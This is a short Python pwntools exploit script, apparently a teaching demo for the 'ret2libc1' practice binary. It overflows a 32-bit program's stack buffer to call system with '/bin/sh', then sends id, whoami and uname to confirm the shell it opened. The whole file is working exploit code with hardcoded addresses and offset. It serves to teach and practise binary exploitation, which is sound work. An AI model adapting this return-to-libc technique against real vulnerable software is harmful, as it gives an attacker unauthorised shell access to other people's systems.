#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc1 演示：system@plt + "/bin/sh"，输出干净。"""
from pwn import *
import os
import time

context(arch='i386', os='linux', log_level='error')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2libc1')
SYSTEM_PLT = 0x08048460
BINSH = 0x08048720
OFFSET = 0x6c + 4


def main():
    payload = b'A' * OFFSET + p32(SYSTEM_PLT) + p32(0xdeadbeef) + p32(BINSH)
    sh = process(BIN)
    sh.sendline(payload)
    time.sleep(0.5)
    sh.sendline(b'echo; echo "uid=$(id -u)($(id -un))"; whoami; uname -m; echo __PWNED__')
    print(sh.recvrepeat(2).decode(errors='replace'))
    sh.close()


if __name__ == '__main__':
    main()
